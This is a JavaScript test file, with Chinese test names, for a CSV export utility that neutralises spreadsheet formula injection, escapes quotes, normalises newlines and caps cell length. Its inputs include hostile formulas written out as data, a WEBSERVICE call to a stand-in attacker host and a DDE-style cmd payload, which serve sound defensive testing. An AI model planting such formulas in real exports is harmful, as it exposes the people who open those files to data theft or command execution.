import test from 'node:test'
import assert from 'node:assert/strict'
import { csvCell, toCsvCell, toCsv, MAX_CELL_LENGTH } from '../src/utils/csv.js'

/** 去掉外层双引号并反转义 "" -> " */
function unquote(cell) {
  assert.ok(cell.startsWith('"') && cell.endsWith('"'), `单元格应被双引号包裹: ${cell}`)
  return cell.slice(1, -1).replace(/""/g, '"')
}

test('toCsvCell 是 csvCell 的别名', () => {
  assert.equal(toCsvCell, csvCell)
})

test('公式注入：= 开头前置单引号', () => {
  const out = csvCell('=WEBSERVICE("http://evil.example/x")')
  assert.equal(unquote(out), '\'=WEBSERVICE("http://evil.example/x")')
  assert.equal(out, '"\'=WEBSERVICE(""http://evil.example/x"")"')
})

test('公式注入：@ SUM 开头前置单引号', () => {
  const out = csvCell('@SUM(1+1)*cmd|')
  assert.equal(unquote(out), "'@SUM(1+1)*cmd|")
})

test('公式注入：+ 与 - 开头前置单引号', () => {
  assert.equal(unquote(csvCell('+1')), "'+1")
  assert.equal(unquote(csvCell('-1')), "'-1")
  assert.equal(unquote(csvCell('-2+3')), "'-2+3")
})

test('公式注入：Tab / CR / LF 开头前置单引号', () => {
  assert.equal(unquote(csvCell('\t=1+1')), "'\t=1+1")
  assert.equal(unquote(csvCell('\r=1+1')), "'\n=1+1")
  assert.equal(unquote(csvCell('\r\n=1+1')), "'\n=1+1")
  assert.equal(unquote(csvCell('\n=1+1')), "'\n=1+1")
})

test('普通值不加单引号', () => {
  assert.equal(unquote(csvCell('hello')), 'hello')
  assert.equal(unquote(csvCell('a=b')), 'a=b')
  assert.equal(unquote(csvCell(123)), '123')
  assert.equal(csvCell(null), '""')
  assert.equal(csvCell(undefined), '""')
})

test('双引号转义为两个双引号', () => {
  assert.equal(csvCell('a"b'), '"a""b"')
  assert.equal(unquote(csvCell('say "hi"')), 'say "hi"')
  assert.equal(csvCell('=A1&"x"'), '"\'=A1&""x"""')
})

test('换行规范为 LF', () => {
  assert.equal(unquote(csvCell('a\r\nb\rc\nd')), 'a\nb\nc\nd')
  assert.equal(csvCell('line1\r\nline2'), '"line1\nline2"')
})

test('单元格长度上限 32767', () => {
  assert.equal(MAX_CELL_LENGTH, 32767)
  const long = 'a'.repeat(40000)
  const out = csvCell(long)
  assert.equal(unquote(out).length, 32767)
  assert.equal(unquote(out), 'a'.repeat(32767))

  const longFormula = '=' + 'b'.repeat(40000)
  const out2 = csvCell(longFormula)
  const content2 = unquote(out2)
  assert.equal(content2.length, 32767)
  assert.equal(content2[0], "'")
  assert.equal(content2[1], '=')
})

test('toCsv：默认带 BOM、CRLF 换行', () => {
  const csv = toCsv([['name', 'value'], ['=cmd', 'x']])
  assert.ok(csv.startsWith('\uFEFF'))
  const body = csv.slice(1)
  const lines = body.split('\r\n')
  assert.equal(lines.length, 2)
  assert.equal(lines[0], '"name","value"')
  assert.equal(lines[1], '"\'=cmd","x"')
})

test('toCsv：可关闭 BOM 并指定 headers', () => {
  const csv = toCsv([['a', 1], ['b', 2]], { headers: ['名称', '数量'], bom: false })
  assert.equal(csv, '"名称","数量"\r\n"a","1"\r\n"b","2"')
})

test('toCsv：对象行 + columns 定义', () => {
  const rows = [
    { sourceIp: '10.0.0.1', count: 3, ignored: 'x' },
    { sourceIp: '=1+1', count: 2, ignored: 'y' }
  ]
  const csv = toCsv(rows, {
    bom: false,
    columns: [{ key: 'sourceIp', label: '源IP' }, { key: 'count', label: '数量' }]
  })
  const lines = csv.split('\r\n')
  assert.equal(lines[0], '"源IP","数量"')
  assert.equal(lines[1], '"10.0.0.1","3"')
  assert.equal(lines[2], '"\'=1+1","2"')
})

test('toCsv：空数组仅输出表头', () => {
  const csv = toCsv([], { bom: false, headers: ['a', 'b'] })
  assert.equal(csv, '"a","b"')
})
